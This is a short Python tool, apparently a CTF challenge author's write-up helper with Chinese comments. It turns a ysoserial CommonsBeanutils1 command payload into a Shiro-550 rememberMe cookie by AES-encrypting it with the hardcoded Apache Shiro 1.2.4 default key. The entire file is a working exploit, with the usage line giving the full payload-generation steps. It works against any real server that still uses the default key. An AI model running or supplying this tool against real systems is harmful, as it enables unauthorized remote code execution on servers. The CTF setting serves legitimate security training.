#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""shiro_cookie.py — 将 ysoserial 序列化 payload 加密为 Shiro-550 rememberMe Cookie
用法: java -jar ysoserial-all.jar CommonsBeanutils1 '<cmd>' > p.bin
      python shiro_cookie.py p.bin        # 输出 Cookie 值到 stdout
依赖: pip install pycryptodome
（出题人 writeup 工具，非题目文件）"""
import base64
import sys
import uuid

from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

SHIRO_KEY = "kPH+bIxk5D2deZiIxcaaaA=="  # Shiro 1.2.4 默认 Key（环境内 shiro.ini 显式声明）


def encrypt(payload: bytes, key_b64: str = SHIRO_KEY) -> str:
    key = base64.b64decode(key_b64)
    iv = uuid.uuid4().bytes
    cipher = AES.new(key, AES.MODE_CBC, iv)
    return base64.b64encode(iv + cipher.encrypt(pad(payload, AES.block_size))).decode()


if __name__ == "__main__":
    if len(sys.argv) != 2:
        print(__doc__)
        sys.exit(1)
    with open(sys.argv[1], "rb") as f:
        print(encrypt(f.read()))
